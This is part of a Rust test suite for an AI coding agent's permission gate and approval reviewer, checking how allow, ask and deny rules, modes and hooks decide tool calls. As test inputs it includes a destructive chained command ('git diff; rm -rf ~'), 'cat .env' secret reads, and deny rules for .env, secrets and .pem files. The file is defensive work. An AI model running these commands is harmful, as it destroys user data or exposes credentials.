        assert!(at("plan mode:") < at("approval reviewer:"));
    }

    /// A deny rule of `read` does not keep a command from the file, and
    /// `permissions check` says so for a command that may run — and what
    /// the sandbox changes — where there is such a rule.
    #[test]
    fn check_says_that_a_read_deny_rule_does_not_hold_a_command() {
        let root = Path::new(ROOT);
        let run = |p: &Policy, tool: &str, args: Value| {
            let arguments = args.to_string();
            let req = Request {
                tool,
                arguments: &arguments,
                needs_approval: tool == "bash",
                mutates: tool == "bash",
                hook_allowed: false,
                hooks: None,
            };
            explain(p, Mode::AskEdits, &req, &args, root)
        };
        let note = |lines: &[String]| -> Option<String> {
            let mut notes = lines.iter().filter(|l| l.contains("`read` deny rule"));
            let note = notes.next().cloned();
            assert_eq!(notes.count(), 0, "said once: {lines:#?}");
            note
        };
        let p = policy(
            &["bash(cat *)"],
            &[],
            &["read(.env*)", "read(secrets/**)", "grep(*.pem)"],
        );
        let cat = json!({"command": "cat .env"});
        let docs = "(docs/permissions.md, \"What a `read` rule covers\")";
        // On the host: allowed by a rule, or asked about.
        let host = format!(
            "  a `read` deny rule does not hold `bash`: this command runs on the host, outside \
             the sandbox, where it can read the files `read(.env*)`, `read(secrets/**)` name \
             like any file of yours, and no `bash` rule tells every command that would. In the \
             sandbox a command has the project and nothing else of your files {docs}"
        );
        let lines = run(&p, "bash", cat.clone());
        assert_eq!(lines[0], "decision: allow");
        assert_eq!(note(&lines), Some(host.clone()));
        let lines = run(&p, "bash", json!({"command": "make"}));
        assert_eq!(lines[0], "decision: ask");
        assert_eq!(note(&lines), Some(host.clone()));
        // In the sandbox: the project is still the command's to read.
        {
            let _reset =
                crate::sandbox::testing::set(crate::sandbox::State::Ready(crate::sandbox::Setup {
                    rootfs: PathBuf::from("/nonexistent/rootfs"),
                    image: false,
                    memory_mb: 64,
                    interp: false,
                    network: Vec::new(),
                    helper: None,
                    notes: Vec::new(),
                }));
            assert_eq!(
                note(&run(&p, "bash", cat.clone())),
                Some(format!(
                    "  a `read` deny rule does not hold `bash`: in the sandbox this command has \
                     the project, with the files `read(.env*)`, `read(secrets/**)` name in it, \
                     and nothing else of your files {docs}"
                ))
            );
            // Asked to run on the host, it is a command on the host.
            let out = json!({"command": "cat .env", "sandbox": false});
            assert_eq!(note(&run(&p, "bash", out)), Some(host.clone()));
        }
        // One rule names its files.
        let one = policy(&[], &[], &["read(.env*)"]);
        let said = note(&run(&one, "bash", cat.clone())).unwrap();
        assert!(
            said.contains("the files `read(.env*)` names like any file"),
            "{said}"
        );
        // Nothing to say: a command that does not run, another tool, and
        // no deny rule of `read` (an ask rule, or another tool's deny).
        let refused = policy(&[], &[], &["read(.env*)", "bash(cat *)"]);
        let lines = run(&refused, "bash", cat.clone());
        assert_eq!((lines[0].as_str(), note(&lines)), ("decision: deny", None));
        assert_eq!(note(&run(&p, "read", json!({"path": ".env"}))), None);
        assert_eq!(note(&run(&p, "grep", json!({"pattern": "x"}))), None);
        let asks = policy(&[], &["read(.env*)"], &["grep(*.pem)", "write(.env*)"]);
        assert_eq!(note(&run(&asks, "bash", cat)), None);
    }

    #[test]
    fn check_lists_what_plan_mode_takes_on_the_users_word() {
        let root = Path::new(ROOT);
        let mut p = policy(&["bash(kubectl *)"], &[], &[]);
        p.vouch(&["kubectl get *".to_string()], Source::User);
        let p = p.vouching(&["terraform show *".to_string()]);
        let run = |mode: Mode, command: &str| {
            let args = json!({ "command": command });
            let arguments = args.to_string();
            let req = Request {
                tool: "bash",
                arguments: &arguments,
                needs_approval: true,
                mutates: true,
                hook_allowed: false,
                hooks: None,
            };
            explain(&p, mode, &req, &args, root)
        };
        let in_force = "  taken to only read, besides what atelier knows to ([plan] reads): \
                        `kubectl get *` (user), `terraform show *` (project)";
        assert_eq!(
            run(Mode::Plan, "kubectl get pods"),
            [
                "decision: allow".to_string(),
                "rule:     bash(kubectl *) (project, /work/proj/atelier.toml)".to_string(),
                "  `kubectl get pods` is allowed by `bash(kubectl *)`".to_string(),
                format!(
                    "  `kubectl get pods` is taken to only read: `kubectl get *` in [plan] \
                     reads ({})",
                    Source::User.describe(root)
                ),
                in_force.to_string(),
            ]
        );
        // Covered by a rule, vouched for by nobody: what would make it run.
        let out = run(Mode::Plan, "kubectl delete pod x");
        assert_eq!(out[0], "decision: deny");
        assert_eq!(
            out[out.len() - 3..],
            [
                "  `kubectl delete pod x` is not known to only read: of this program only \
                 `--version` is known to only read",
                "  a command you know to only read runs in plan mode once `[plan] reads` names it",
                in_force,
            ]
        );
        // Named already, and not run as it is written: nothing to add.
        let out = run(Mode::Plan, "kubectl get pods -n $NS");
        assert_eq!(out[0], "decision: deny");
        assert_eq!(
            out[out.len() - 2..],
            [
                "  `kubectl get pods -n $NS` is taken to only read as written (`kubectl get *` \
                 in `[plan] reads`), and the shell computes some of its words",
                in_force,
            ]
        );
        // Vouched for, covered by no rule: the half that is missing.
        let out = run(Mode::Plan, "terraform show");
        assert_eq!(out[0], "decision: deny");
        assert_eq!(
            out[out.len() - 3..],
            [
                "  `terraform show` is taken to only read: `terraform show *` in [plan] reads \
                 (project, /work/proj/atelier.toml)",
                "  `[plan] reads` says what a command does, not that it may run: plan mode \
                 runs it once an allow rule with a pattern covers it too",
                in_force,
            ]
        );
        // The list is plan mode's: no other mode's answer mentions it.
        let out = run(Mode::AutoEdit, "kubectl get pods");
        assert!(!out.iter().any(|l| l.contains("[plan] reads")), "{out:?}");
    }

    #[test]
    fn ask_edits_asks_before_confined_edits_unless_a_rule_allows() {
        let mut gate = Gate::new("ask-edits", perms(&["edit(docs/**)"], &[], &[]));
        gate.mode = Mode::AskEdits;
        let mut ui = Scripted::new(|| Approval::Deny);
        let write = json!({"path": "a.txt", "content": "x"});
        assert_eq!(
            gate.call("write", write.clone(), false, &mut ui)
                .unwrap_err(),
            DENIED
        );
        assert_eq!(
            gate.call("node", json!({"code": "1"}), false, &mut ui)
                .unwrap_err(),
            DENIED
        );
        assert_eq!(ui.asked, 2);
        // Reads and rule-allowed edits do not ask.
        assert!(
            gate.call("read", json!({"path": "a.txt"}), false, &mut ui)
                .is_ok()
        );
        assert!(
            gate.call("edit", json!({"path": "docs/x.md"}), false, &mut ui)
                .is_ok()
        );
        assert_eq!(ui.asked, 2);
        assert_eq!(
            gate.call("edit", json!({"path": "src/x.rs"}), false, &mut ui)
                .unwrap_err(),
            DENIED
        );
        // The same calls run unasked in auto-edit.
        gate.mode = Mode::AutoEdit;
        assert!(gate.call("write", write, false, &mut ui).is_ok());
        assert_eq!(ui.asked, 3);
    }

    #[test]
    fn always_in_ask_edits_saves_a_rule_for_that_file() {
        let mut gate = Gate::new("ask-edits-always", Permissions::default());
        gate.mode = Mode::AskEdits;
        let mut ui = Scripted::new(|| Approval::Always);
        let write = json!({"path": "a.txt", "content": "x"});
        assert!(gate.call("write", write.clone(), false, &mut ui).is_ok());
        let saved = &gate.settings.permissions.allow;
        assert_eq!(saved.len(), 1, "{saved:?}");
        assert!(saved[0].starts_with("write(") && saved[0].ends_with("a.txt)"));
        assert!(gate.call("write", write, false, &mut ui).is_ok());
        assert_eq!(ui.asked, 1);
        let other = json!({"path": "b.txt", "content": "x"});
        assert!(gate.call("write", other, false, &mut ui).is_ok());
        assert_eq!(ui.asked, 2);
    }

    // ── explanations ────────────────────────────────────────────────────

    #[test]
    fn check_explains_what_the_mode_decided() {
        let p = policy(&["bash(git log *)"], &[], &[]);
        let root = Path::new(ROOT);
        let run = |mode: Mode, tool: &str, args: Value, needs: bool| {
            let arguments = args.to_string();
            let req = Request {
                tool,
                arguments: &arguments,
                needs_approval: needs,
                mutates: modifies(tool, &args),
                hook_allowed: false,
                hooks: None,
            };
            explain(&p, mode, &req, &args, root)
        };
        let write = json!({"path": "a.txt"});

        let out = run(Mode::Plan, "write", write.clone(), false);
        assert_eq!(out[0], "decision: deny");
        assert!(
            out.iter().any(|l| l.starts_with("mode:     plan")),
            "{out:?}"
        );
        let out = run(Mode::Plan, "bash", json!({"command": "make"}), true);
        assert_eq!(out[0], "decision: deny");
        assert!(out.iter().any(|l| l.contains("allow rule with a pattern")));
        let out = run(Mode::Plan, "bash", json!({"command": "git log -3"}), true);
        assert_eq!(out[0], "decision: allow");
        assert!(!out.iter().any(|l| l.starts_with("mode:")), "{out:?}");
        // Covered by the rule, and not a command that only reads: why.
        let args = json!({"command": "git log --output=x"});
        let out = run(Mode::Plan, "bash", args.clone(), true);
        assert_eq!(out[0], "decision: deny", "{out:?}");
        assert!(out.iter().any(|l| l.contains("known to only read")));
        assert!(
            out.iter()
                .any(|l| l.contains("`--output=x` makes `git log` write")),
            "{out:?}"
        );
        let out = run(Mode::AutoEdit, "bash", args, true);
        assert_eq!(out[0], "decision: allow", "{out:?}");
        assert!(!out.iter().any(|l| l.contains("only read")), "{out:?}");

        let out = run(Mode::AskEdits, "write", write.clone(), false);
        assert_eq!(out[0], "decision: ask");
        assert!(out.iter().any(|l| l.starts_with("mode:     ask-edits")));

        let out = run(Mode::Yolo, "bash", json!({"command": "make"}), true);
        assert_eq!(out[0], "decision: allow");
        assert!(out.iter().any(|l| l.starts_with("mode:     yolo")));

        // Where the mode changes nothing, it is not mentioned.
        for mode in Mode::ALL {
            let out = run(mode, "read", json!({"path": "a.txt"}), false);
            assert_eq!(out[0], "decision: allow", "{mode}");
            assert!(!out.iter().any(|l| l.starts_with("mode:")), "{mode}");
        }
        let out = run(Mode::AutoEdit, "write", write, false);
        assert_eq!(
            out,
            [
                "decision: allow",
                "rule:     none — `write` runs without asking by default"
            ]
        );
    }

    #[test]
    fn check_says_what_a_search_leaves_out() {
        let p = policy(
            &[],
            &["read(*.key)", "tree(docs/**)"],
            &["grep(*.pem)", "read(.env*)", "ls(build)"],
        );
        let root = Path::new(ROOT);
        let run = |tool: &str, args: Value| {
            let arguments = args.to_string();
            let req = Request {
                tool,
                arguments: &arguments,
                needs_approval: false,
                mutates: false,
                hook_allowed: false,
                hooks: None,
            };
            explain(&p, Mode::AutoEdit, &req, &args, root)
        };
        // The search runs, and the rules it is kept from are named.
        assert_eq!(
            run("grep", json!({"pattern": "x"})),
            [
                "decision: allow",
                "rule:     none — `grep` runs without asking by default",
                "  leaves out the paths `grep(*.pem)` (project, /work/proj/atelier.toml) names",
                "  leaves out the paths `read(.env*)` (project, /work/proj/atelier.toml) names",
                "  leaves out the paths `read(*.key)` (project, /work/proj/atelier.toml) names",
            ]
        );
        assert_eq!(run("ls", json!({})).len(), 3);
        assert_eq!(run("glob", json!({"pattern": "*"})).len(), 2);
        // An ask rule that reaches below the start asks, and says so.
        let out = run("tree", json!({}));
        assert_eq!(out[0], "decision: ask");
        assert_eq!(out[2], "  `tree` from `.` would reach paths the rule names");
        // Pointed at what a rule names: refused, with nothing to leave out.
        let out = run("grep", json!({"pattern": "x", "path": "a.pem"}));
        assert_eq!(out[0], "decision: deny");
        assert_eq!(out.len(), 2, "{out:?}");
    }

    #[test]
    fn check_explains_the_decision() {
        let p = policy(&["bash(git diff *)"], &["read(.env*)"], &["bash(rm *)"]);
        let root = Path::new(ROOT);
        let run = |tool: &str, args: Value, needs: bool| {
            let arguments = args.to_string();
            let req = Request {
                tool,
                arguments: &arguments,
                needs_approval: needs,
                mutates: modifies(tool, &args),
                hook_allowed: false,
                hooks: None,
            };
            explain(&p, Mode::AutoEdit, &req, &args, root)
        };

        let out = run("bash", json!({"command": "git diff --stat"}), true);
        assert_eq!(out[0], "decision: allow");
        assert!(out[1].contains("bash(git diff *)") && out[1].contains("project"));

        let out = run("bash", json!({"command": "git diff; rm -rf ~"}), true);
        assert_eq!(out[0], "decision: deny");
        assert!(out[1].contains("bash(rm *)"));

        let out = run("bash", json!({"command": "git diff && make"}), true);
        assert_eq!(out[0], "decision: ask");
        assert!(
            out.iter()
                .any(|l| l.contains("no allow rule covers `make`"))
        );
        assert!(out.iter().any(|l| l.contains("`git diff` is allowed by")));

        let out = run("bash", json!({"command": "git diff <<EOF"}), true);
        assert_eq!(out[0], "decision: ask");
        assert!(out.iter().any(|l| l.contains("heredoc")), "{out:?}");

        let out = run("read", json!({"path": ".env"}), false);
        assert_eq!(out[0], "decision: ask");
        let out = run("read", json!({"path": "src/a.rs"}), false);
        assert_eq!(out[0], "decision: allow");
        assert!(out[1].contains("by default"));
    }

    // ── the approval reviewer ───────────────────────────────────────────

    /// A reviewer's model that answers every request the same way, and
    /// counts them.
    struct Judge {
        reply: Result<&'static str, reviewer::Failure>,
        asked: usize,
    }

    impl Judge {
        fn new(reply: &'static str) -> Self {
            Self {
                reply: Ok(reply),
                asked: 0,
            }
        }

        fn failing(why: &str) -> Self {
            Self {
                reply: Err(reviewer::Failure::Failed(why.to_string())),
                asked: 0,
            }
        }

        fn answer(&mut self) -> Result<reviewer::Reply, reviewer::Failure> {
            self.asked += 1;
            self.reply.clone().map(|text| reviewer::Reply {
                text: text.to_string(),
                model: "test/judge".to_string(),
            })
        }
    }

    const ALLOWS: &str = r#"{"decision":"allow","risk":"low","reason":"runs the tests"}"#;
    const DENIES: &str = r#"{"decision":"deny","risk":"high","reason":"wipes the build cache"}"#;
    const ASKS: &str = r#"{"decision":"ask","risk":"medium","reason":"not sure what it does"}"#;

    /// Rules with the reviewer switched on.
    fn reviewing(when: ReviewerWhen, allow: &[&str], deny: &[&str]) -> Permissions {
        Permissions {
            reviewer: Some(ReviewerSettings {
                enabled: true,
                when,
                ..ReviewerSettings::default()
            }),
            ..perms(allow, &[], deny)
        }
    }

    use crate::settings::{ReviewerSettings, ReviewerWhen};
    use ReviewerWhen::{Always, Unattended};

    /// Everything that decides without asking decides first, and the
    /// reviewer never hears of the call.
    #[test]
    fn the_reviewer_is_put_only_what_would_ask() {
        let rules = reviewing(Always, &["bash(ls *)"], &["bash(rm *)"]);
        let mut gate = Gate::new("reviewer-order", rules);
        let mut judge = Judge::new(ALLOWS);
        let mut ui = Scripted::new(|| Approval::Deny);

        // A deny rule: final.
        let err = gate
            .judged_bash("rm -rf x", &mut judge, &mut ui)
            .unwrap_err();
        assert!(err.contains("refused by the permission rule"), "{err}");
        // An allow rule: nothing to review.
        assert!(gate.judged_bash("ls -la", &mut judge, &mut ui).is_ok());
        // Plan mode: nobody is asked to approve a change, the reviewer
        // included.
        gate.mode = Mode::Plan;
        let err = gate.judged_bash("make", &mut judge, &mut ui).unwrap_err();
        assert!(err.contains("plan mode"), "{err}");
        gate.mode = Mode::AutoEdit;
        // A `pre_tool` hook's approval answers the prompt.
        let hooked = gate.judged(
            "bash",
            json!({"command": "make"}),
            Some(true),
            None,
            Some(&mut judge),
            &mut ui,
        );
        assert!(hooked.is_ok());
        assert_eq!((judge.asked, ui.asked), (0, 0));
        assert!(ui.reviews.is_empty());

        // What is left would ask: that goes to the reviewer.
        assert!(gate.judged_bash("cargo test", &mut judge, &mut ui).is_ok());
        assert_eq!((judge.asked, ui.asked), (1, 0));
        assert_eq!(
            ui.reviews,
            ["⚖ reviewer allowed bash (low): runs the tests"]
        );
    }

    /// A `permission_request` hook answers in the user's place, and so
    /// before the reviewer does.
    #[cfg(unix)]
    #[test]
    fn a_permission_request_hooks_answer_wins_over_the_reviewer() {
        let mut gate = Gate::new("reviewer-hook", reviewing(Always, &[], &[]));
        let hook = |command: &str| {
            let config = crate::settings::HookConfig {
                event: "permission_request".to_string(),
                matcher: None,
                command: command.to_string(),
                timeout_secs: None,
            };
            crate::hooks::Hooks::load(&gate.dir, &[config], None, crate::trust::State::Trusted)
        };
        let (allows, denies) = (hook(r#"echo '{"decision":"allow"}'"#), hook("exit 2"));
        let make = || json!({"command": "make"});
        let mut ui = Scripted::new(|| Approval::Deny);

        // The hook allows what the reviewer would deny…
        let mut judge = Judge::new(DENIES);
        let allowed = gate.judged(
            "bash",
            make(),
            None,
            Some(&allows),
            Some(&mut judge),
            &mut ui,
        );
        assert!(allowed.is_ok());
        // …and denies what the reviewer would allow.
        let mut lenient = Judge::new(ALLOWS);
        let denied = gate.judged(
            "bash",
            make(),
            None,
            Some(&denies),
            Some(&mut lenient),
            &mut ui,
        );
        assert_eq!(denied.unwrap_err(), DENIED);
        assert_eq!((judge.asked, lenient.asked, ui.asked), (0, 0, 0));
    }

    /// The reviewer's allow runs the call once: no rule is saved, so the
    /// next call like it is reviewed again. "Always" stays a person's.
    #[test]
    fn the_reviewers_allow_saves_nothing() {
        let mut gate = Gate::new("reviewer-saves", reviewing(Always, &[], &[]));
        let mut judge = Judge::new(ALLOWS);
        let mut ui = Scripted::new(|| Approval::Always);
        for _ in 0..2 {
            assert!(gate.judged_bash("cargo test", &mut judge, &mut ui).is_ok());
        }
        assert_eq!((judge.asked, ui.asked), (2, 0));
        assert!(gate.settings.permissions.allow.is_empty());
        assert!(!Settings::path(&gate.dir).exists(), "nothing was written");

        // Left to the user, their "always" saves the rule as ever — and
        // the rule then keeps the call from the reviewer.
        let mut unsure = Judge::new(ASKS);
        assert!(gate.judged_bash("cargo test", &mut unsure, &mut ui).is_ok());
        assert_eq!((unsure.asked, ui.asked), (1, 1));
        assert_eq!(gate.settings.permissions.allow, ["bash(cargo test)"]);
        assert!(gate.judged_bash("cargo test", &mut unsure, &mut ui).is_ok());
        assert_eq!((unsure.asked, ui.asked), (1, 1));
    }

    #[test]
    fn the_reviewers_deny_is_the_tool_result() {
        let mut gate = Gate::new("reviewer-deny", reviewing(Always, &[], &[]));
        let mut judge = Judge::new(DENIES);
        let mut ui = Scripted::new(|| Approval::Once);
        let err = gate
            .judged_bash("cargo clean", &mut judge, &mut ui)
            .unwrap_err();
        assert!(
            err.starts_with("error: the approval reviewer denied this call (high risk)"),
            "{err}"
        );
        assert!(err.contains("wipes the build cache"), "{err}");
        assert!(err.contains("do not retry the same call in another form"));
        // The user was not asked to overrule it.
        assert_eq!((judge.asked, ui.asked), (1, 0));
        assert_eq!(
            ui.reviews,
            ["⚖ reviewer denied bash (high): wipes the build cache"]
        );
    }

    /// `when = "unattended"`, the default, leaves an interface with a user
    /// alone: the prompt is theirs.
    #[test]
    fn where_a_user_can_answer_the_reviewer_waits_to_be_told_always() {
        let mut gate = Gate::new("reviewer-when", reviewing(Unattended, &[], &[]));
        let mut judge = Judge::new(DENIES);
        let mut ui = Scripted::new(|| Approval::Once);
        assert!(gate.judged_bash("make", &mut judge, &mut ui).is_ok());
        assert_eq!((judge.asked, ui.asked), (0, 1));

        // Switched off, or no way to its model: as without one.
        let mut off = reviewing(Always, &[], &[]);
        off.reviewer.as_mut().unwrap().enabled = false;
        let mut gate = Gate::new("reviewer-off", off);
        assert!(gate.judged_bash("make", &mut judge, &mut ui).is_ok());
        let mut gate = Gate::new("reviewer-hostless", reviewing(Always, &[], &[]));
        assert!(gate.bash("make", &mut ui).is_ok());
        assert_eq!((judge.asked, ui.asked), (0, 3));
    }

    /// Anything short of a valid verdict is an "ask": with a user, they are
    /// asked — once, and the reviewer is not tried again.
    #[test]
    fn a_failed_review_asks_the_user_where_there_is_one() {
        let failures = [
            Judge::new("Sure, that looks fine."),
            Judge::new(r#"{"decision":"allow","risk":"critical","reason":"it is fine"}"#),
            Judge::failing("the request failed: connection refused"),
            Judge::failing("mock/judge did not answer within 30 s"),
        ];
        for mut judge in failures {
            let mut gate = Gate::new("reviewer-fail-user", reviewing(Always, &[], &[]));
            let mut yes = Scripted::new(|| Approval::Once);
            assert!(gate.judged_bash("make", &mut judge, &mut yes).is_ok());
            let mut no = Scripted::new(|| Approval::Deny);
            assert_eq!(
                gate.judged_bash("make", &mut judge, &mut no).unwrap_err(),
                DENIED
            );
            assert_eq!((judge.asked, yes.asked, no.asked), (2, 1, 1));
            assert_eq!(yes.reviews.len(), 1, "{:?}", yes.reviews);
        }
    }

    /// Without a user the same failures refuse the call — and a valid
    /// "allow" runs what would have been refused for want of an answer.
    #[test]
    fn with_nobody_to_ask_the_reviewer_decides_and_fails_closed() {
        let mut gate = Gate::new("reviewer-nobody", reviewing(Unattended, &[], &[]));
        let headless = || Scripted {
            absent: true,
            ..Scripted::new(|| Approval::Deny)
        };

        let mut judge = Judge::new(ALLOWS);
        let mut ui = headless();
        assert!(gate.judged_bash("cargo test", &mut judge, &mut ui).is_ok());
        assert_eq!((judge.asked, ui.asked), (1, 0));

        let mut judge = Judge::new(DENIES);
        let err = gate.judged_bash("make", &mut judge, &mut headless());
        assert!(err.unwrap_err().contains("the approval reviewer denied"));

        for mut judge in [
            Judge::new(ASKS),
            Judge::new("allow"),
            Judge::new(r#"{"decision":"allow","risk":"critical","reason":"x"}"#),
            Judge::failing("the request failed: HTTP 500"),
            Judge::failing("mock/judge did not answer within 30 s"),
        ] {
            let mut ui = headless();
            // The interface's own refusal: there is nobody to overrule it.
            assert_eq!(
                gate.judged_bash("make", &mut judge, &mut ui).unwrap_err(),
                DENIED
            );
            assert_eq!(judge.asked, 1, "the request is never retried");
            assert_eq!(ui.reviews.len(), 1, "{:?}", ui.reviews);
        }
    }

    /// A client that is there but does not answer (`serve` past its
    /// approval timeout): the reviewer gets the call the client left open —
    /// unless it already had its say.
    #[test]
    fn an_unanswered_prompt_goes_to_the_reviewer_once() {
        let silent = || Scripted {
            unanswered: true,
            ..Scripted::new(|| Approval::Deny)
        };
        let mut gate = Gate::new("reviewer-silent", reviewing(Unattended, &[], &[]));
        let mut judge = Judge::new(ALLOWS);
        let mut ui = silent();
        assert!(gate.judged_bash("cargo test", &mut judge, &mut ui).is_ok());
        assert_eq!((judge.asked, ui.asked), (1, 1));

        // A refusal somebody gave stands.
        let mut ui = Scripted::new(|| Approval::Deny);
        assert_eq!(
            gate.judged_bash("cargo test", &mut judge, &mut ui)
                .unwrap_err(),
            DENIED
        );
        assert_eq!(judge.asked, 1);

        // Asked first (`always`), it said "ask"; the silence that follows
        // is not put to it again.
        let mut gate = Gate::new("reviewer-silent-always", reviewing(Always, &[], &[]));
        let mut unsure = Judge::new(ASKS);
        let mut ui = silent();
        assert_eq!(
            gate.judged_bash("make", &mut unsure, &mut ui).unwrap_err(),
            DENIED
        );
        assert_eq!((unsure.asked, ui.asked), (1, 1));
    }

    /// A project that is not trusted cannot switch the reviewer on — it
    /// would be choosing the judge of its own commands — but can switch
    /// the user's off.
    #[test]
    fn an_untrusted_projects_reviewer_does_not_count() {
        let mut gate = Gate::new("reviewer-untrusted", reviewing(Always, &[], &[]));
        gate.trust = crate::trust::testing::closed(&gate.dir);
        let mut judge = Judge::new(ALLOWS);
        let mut ui = Scripted::new(|| Approval::Deny);
        assert_eq!(
            gate.judged_bash("make", &mut judge, &mut ui).unwrap_err(),
            DENIED
        );
        assert_eq!((judge.asked, ui.asked), (0, 1));

        let user = reviewing(Always, &[], &[]);
        let on = |project: &Permissions| {
            let project = gate.trust.permissions(project);
            Policy::new(&project, &user, None).reviewer().is_some()
        };
        assert!(on(&Permissions::default()));
        let mut off = reviewing(Always, &[], &[]);
        off.reviewer.as_mut().unwrap().enabled = false;
        assert!(!on(&off));
        // Trusted, the project's table is the one in force.
        let trusted = crate::trust::testing::open(&gate.dir);
        let mut theirs = reviewing(Unattended, &[], &[]);
        theirs.reviewer.as_mut().unwrap().model = Some("local/judge".to_string());
        let in_force = Policy::new(&trusted.permissions(&theirs), &user, None);
        let setup = in_force.reviewer().unwrap();
        assert_eq!(setup.source, Source::Project);
        assert!(!setup.always());
        let listed = in_force.listing(Path::new(ROOT)).join("\n");
        assert!(
            listed.contains(
                "approval reviewer: on (project) — the model local/judge answers where nobody \
                 can be asked, under the built-in policy"
            ),
            "{listed}"
        );
        let none = policy(&[], &[], &[]).listing(Path::new(ROOT)).join("\n");
        assert!(none.contains("approval reviewer: off"), "{none}");
    }

    /// A background subagent's calls: the rules first, then the reviewer in
    /// place of the refusal for want of a user — which stays the answer to
    /// everything the reviewer does not clearly decide.
    #[test]
    fn unattended_approval_goes_through_the_reviewer() {
        const NOBODY: &str = "error: nobody to ask";
        let policy = Policy::new(
            &reviewing(Unattended, &["bash(ls *)"], &["bash(rm *)"]),
            &Permissions::default(),
            None,
        );
        let decide = |command: &str, judge: Option<&mut Judge>| {
            let arguments = json!({ "command": command }).to_string();
            let req = Request {
                tool: "bash",
                arguments: &arguments,
                needs_approval: true,
                hook_allowed: false,
                hooks: None,
                mutates: true,
            };
            let mut lines = Vec::new();
            let mut show = |shown: Shown| {
                if let Shown::Verdict(record) = shown {
                    lines.push(record.line());
                }
            };
            let root = Path::new(ROOT);
            let result = match judge {
                Some(judge) => {
                    let mut host = reviewer::Host {
                        call: &mut |_| judge.answer(),
                        context: &reviewer::Context::default,
                        preflight: false,
                    };
                    let host = Some(&mut host);
                    approve_unattended(&policy, root, Mode::AutoEdit, &req, NOBODY, host, &mut show)
                }
                None => {
                    approve_unattended(&policy, root, Mode::AutoEdit, &req, NOBODY, None, &mut show)
                }
            };
            (result, lines)
        };

        let mut judge = Judge::new(ALLOWS);
        assert!(decide("ls -la", Some(&mut judge)).0.is_ok());
        let (denied, _) = decide("rm -rf x", Some(&mut judge));
        assert!(denied.unwrap_err().contains("permission rule"));
        assert_eq!(judge.asked, 0);
        // Without a way to the model, as before.
        assert_eq!(decide("cargo test", None).0.unwrap_err(), NOBODY);

        let (allowed, lines) = decide("cargo test", Some(&mut judge));
        assert!(allowed.is_ok());
        assert_eq!(lines, ["⚖ reviewer allowed bash (low): runs the tests"]);
        let (denied, _) = decide("cargo clean", Some(&mut Judge::new(DENIES)));
        assert!(denied.unwrap_err().contains("the approval reviewer denied"));
        for mut judge in [
            Judge::new(ASKS),
            Judge::new("not json"),
            Judge::failing("mock/judge did not answer within 30 s"),
        ] {
            let (refused, lines) = decide("make", Some(&mut judge));
            assert_eq!(refused.unwrap_err(), NOBODY);
            assert_eq!((judge.asked, lines.len()), (1, 1));
        }
    }

    /// The reviewer is told why the call asks.
    #[test]
    fn the_reviewer_is_told_why_the_call_asks() {
        let why = |policy: &Policy, mode: Mode, tool: &str, args: Value, needs_approval: bool| {
            let arguments = args.to_string();
            let req = Request {
                tool,
                arguments: &arguments,
                needs_approval,
                hook_allowed: false,
                hooks: None,
                mutates: true,
            };
            let (ruling, verdict) = judge(policy, mode, &req, &args, Path::new(ROOT));
            assert_eq!(ruling, Ruling::Ask);
            why_asked(&req, &verdict, mode)
        };
        let rules = policy(&[], &["bash(git push *)"], &[]);
        let bash = |command: &str| json!({ "command": command });
        assert_eq!(
            why(
                &rules,
                Mode::AutoEdit,
                "bash",
                bash("git push origin"),
                true
            ),
            "the permission rule `bash(git push *)` asks before this runs"
        );
        assert_eq!(
            why(&rules, Mode::AutoEdit, "bash", bash("make"), true),
            "`bash` asks by default, and no allow rule covers this call"
        );
        let write = json!({"path": "a.txt", "content": "x"});
        assert!(why(&rules, Mode::AskEdits, "write", write, false).contains("ask-edits mode"));
    }

    #[test]
    fn listing_groups_rules_by_source() {
        let p = Policy::new(
            &perms(&["bash(ls *)"], &[], &["bash(rm *)", "oops("]),
            &perms(&[], &["read(.env*)"], &[]),
            None,
        );
        let lines = p.listing(Path::new(ROOT));
        let text = lines.join("\n");
        let project = text.find("project,").unwrap();
        let user = text.find("user").unwrap();
        let at = |needle: &str| {
            text.find(needle)
                .unwrap_or_else(|| panic!("{needle}: {text}"))
        };
        assert!(project < at("deny  bash(rm *)") && at("deny  bash(rm *)") < user);
        assert!(at("allow bash(ls *)") < user);
        assert!(at("ask   read(.env*)") > user);
        assert!(text.contains("! ignored deny rule `oops(`"));
        assert!(
            policy(&[], &[], &[])
                .listing(Path::new(ROOT))
                .join("\n")
                .contains("(none)")
        );
    }
}
